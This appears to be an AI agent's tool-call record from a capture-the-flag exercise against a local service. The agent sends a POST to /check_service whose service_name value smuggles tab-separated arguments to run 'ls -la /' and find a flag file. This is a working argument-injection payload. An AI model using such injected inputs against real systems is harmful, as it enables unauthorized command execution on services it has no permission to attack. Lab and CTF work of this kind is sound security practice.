# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 列根目录定位 FLAG 文件

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 观察根目录列表定位 FLAG 文件","directly_call_identifier":"exploit_tab_ls_10","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32856","body":"{\"service_name\": \"-t\\tcustom\\tls\\t-la\\t/\"}","concurrent":1,"content-type":"application/json","method":"POST","paths":"/check_service","timeout":15},"human_readable_thought":"列根目录定位 FLAG 文件","identifier":"exploit_tab_ls_root","next_movements":[],"server_name":""}
```

